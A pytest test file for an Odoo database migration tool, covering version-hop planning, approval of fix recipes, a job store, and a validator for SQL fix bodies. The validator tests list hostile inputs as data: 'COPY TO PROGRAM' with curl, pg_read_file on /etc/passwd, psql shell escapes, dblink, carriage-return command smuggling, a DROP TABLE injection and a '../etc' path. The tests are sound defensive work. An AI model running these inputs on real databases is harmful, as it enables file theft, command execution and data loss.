import pytest

from odoo_open_migrate import hops
from odoo_open_migrate.job import App, Error, Job, JobStore, NoJob
from odoo_open_migrate.recipe import BadFix, Fix, Recipe


def test_plan_is_one_version_at_a_time():
    assert hops.plan(17, 19) == [("17.0", "18.0"), ("18.0", "19.0")]
    assert hops.plan(16, 17) == [("16.0", "17.0")]
    assert hops.plan(19, 19) == []  # on the target already: no version hop


@pytest.mark.parametrize(
    ("source", "target", "reason"),
    [
        (15, 19, "too_old"),
        (18, 17, "too_new"),
        (18, 20, "target_unsupported"),
    ],
)
def test_plan_refuses(source, target, reason):
    with pytest.raises(hops.NoWay) as exc:
        hops.plan(source, target)
    assert exc.value.reason == reason


def test_targets_newest_first():
    assert hops.targets(16) == [19, 18, 17]
    assert hops.targets(18) == [19]
    assert hops.targets(19) == [19]  # on the newest already: checked and packed again
    assert hops.targets(20) == []
    assert hops.targets(15) == []


def test_label():
    assert hops.label(("17.0", "18.0")) == "17.0 to 18.0"


def fix(**kw):
    base = {"hop": "17.0 to 18.0", "when": "pre", "kind": "sql", "body": "SELECT 1", "why": "x"}
    return Fix(**{**base, **kw})


def test_recipe_runs_only_approved_fixes_in_order(tmp_path):
    recipe = Recipe()
    a = recipe.propose(fix(body="UPDATE a SET b = 1"))
    b = recipe.propose(fix(body="UPDATE c SET d = 1"))
    recipe.propose(fix(when="post"))
    assert recipe.for_hop("17.0 to 18.0", "pre") == []
    recipe.approve(b.id)
    recipe.approve(a.id)
    assert [f.body for f in recipe.for_hop("17.0 to 18.0", "pre")] == [a.body, b.body]
    assert len(recipe.pending()) == 1
    recipe.save(tmp_path / "r.json")
    again = Recipe.load(tmp_path / "r.json")
    assert again.to_dict() == recipe.to_dict()


def test_propose_resets_approval():
    recipe = Recipe()
    assert recipe.propose(fix(approved=True)).approved is False


@pytest.mark.parametrize(
    ("kw", "reason"),
    [
        ({"when": "during"}, "bad_when"),
        ({"kind": "python"}, "bad_kind"),
        ({"body": " "}, "empty_body"),
        ({"kind": "rename", "body": "only_one"}, "bad_rename"),
        ({"why": ""}, "no_why"),
    ],
)
def test_bad_fixes(kw, reason):
    with pytest.raises(BadFix) as exc:
        Recipe().propose(fix(**kw))
    assert exc.value.reason == reason


def test_reject_and_unknown_fix():
    recipe = Recipe()
    f = recipe.propose(fix())
    recipe.reject(f.id)
    assert recipe.fixes == []
    with pytest.raises(BadFix):
        recipe.approve("nope")


def test_job_round_trip(tmp_path):
    store = JobStore(tmp_path)
    job = Job(id=store.new_id(), filename="demo.zip", source="17.0", edition="community", modules=3)
    job.hops = ["17.0 to 18.0", "18.0 to 19.0"]
    job.done_hops = ["17.0 to 18.0"]
    job.apps = [App(module="x_quote", kind="other")]
    job.error = Error(reason="hop_failed", detail="d", hop="18.0 to 19.0")
    store.save(job)
    again = store.get(job.id)
    assert again == job
    assert again.step == (2, 2)
    assert again.to_dict()["step"] == [2, 2]
    assert [j.id for j in store.all()] == [job.id]


def test_job_store_refuses_odd_ids(tmp_path):
    store = JobStore(tmp_path)
    with pytest.raises(NoJob):
        store.get("../etc")
    with pytest.raises(NoJob):
        store.get("abc")


def _sql_fix(body):
    return Fix(hop="18.0 to 19.0", when="pre", kind="sql", body=body, why="test")


@pytest.mark.parametrize(
    "body",
    [
        "UPDATE a SET b = 1; \\! id",
        "\\c postgres",
        "SELECT 1 \\gexec",
        "COPY res_partner TO PROGRAM 'curl example.com'",
        "copy res_partner from program 'id'",
        "COPY res_partner TO '/tmp/partners.csv'",
        "COPY (SELECT 1) TO E'/tmp/x'",
        "ALTER SYSTEM SET log_statement = 'none'",
        "CREATE EXTENSION dblink",
        "create or replace extension x",
        "SELECT lo_import('/etc/passwd')",
        "SELECT lo_export(1, '/tmp/x')",
        "SELECT pg_read_file('/etc/passwd')",
        "SELECT pg_ls_dir('/')",
        "SELECT pg_read_binary_file('/x')",
        "SELECT * FROM dblink('host=x', 'SELECT 1') AS t(a int)",
        "DO $$ BEGIN EXECUTE 'COPY x TO ''/tmp/f'''; END $$",
        "UPDATE a SET b = 'unclosed",
        "UPDATE res_users SET login = login; --\rCOPY (SELECT 1) TO PROGRAM 'x'",
        "UPDATE res_users SET login = login;\rSELECT 1",
        "UPDATE x SET y = name'\\'; COPY (SELECT 1) TO PROGRAM 'x' --'",
    ],
)
def test_sql_fix_bodies_refused(body):
    with pytest.raises(BadFix) as err:
        _sql_fix(body).validate()
    assert err.value.reason == "bad_sql"


@pytest.mark.parametrize(
    "body",
    [
        "UPDATE res_partner SET comment = E'line\\nnext' WHERE id = 1",
        "UPDATE res_partner SET a = 1;\r\nUPDATE res_partner SET b = 2",
        "UPDATE res_partner SET name = '\\! not a command'",
        "DELETE FROM ir_ui_view WHERE key = 'website.copy_to_program_page'",
        "UPDATE x SET y = 1 -- copy to the right column",
        "COPY_TEMPLATE_TO_X",
    ],
)
def test_sql_fix_bodies_allowed(body):
    _sql_fix(body).validate()


@pytest.mark.parametrize(
    "kind, body",
    [("rename", "old new;drop"), ("rename", "Old new"), ("uninstall", "a b"),
     ("uninstall", "x'; DROP TABLE y; --")],
)  # fmt: skip
def test_module_names_checked_when_proposed(kind, body):
    fix = Fix(hop="18.0 to 19.0", when="pre", kind=kind, body=body, why="test")
    with pytest.raises(BadFix) as err:
        fix.validate()
    assert err.value.reason in ("bad_module", "bad_rename")


def test_fix_body_too_long():
    with pytest.raises(BadFix) as err:
        _sql_fix("SELECT 1;" * 20_000).validate()
    assert err.value.reason == "body_too_long"
